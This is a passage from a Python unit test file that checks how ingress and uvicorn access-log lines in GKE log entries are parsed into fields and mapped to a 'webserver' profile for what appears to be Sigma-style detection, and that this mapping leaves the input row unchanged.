        for line in (ingress("GET", "/a?b=1", 200), uvicorn("GET", "/a?b=1", 200), uvicorn("GET", "/a?b=1", 200, before="[2026-12-20 10:00:00 +0000] [7] [INFO] "), uvicorn("GET", "/a?b=1", 200, before="")):
            n = read([gke(line), gke("started")])[0]["n"]
            self.assertEqual({k: n.get(k) for k in want}, want, line)
            self.assertIn((None, "webserver", None), S.profiles(X.sigma_event(X._flat(gke(line)))))
        self.assertEqual(read([gke(ingress("GET", "/", 200, "2001:db8::7")), gke("x")])[0]["n"]["src_ip"], "2001:db8::7")

    def test_the_row_stays_as_it_is(self):
        flat = X._flat(gke(ingress("GET", "/", 200)))
        before = dict(flat)
        X.sigma_event(flat)
        self.assertEqual(flat, before)


if __name__ == "__main__":
    unittest.main()
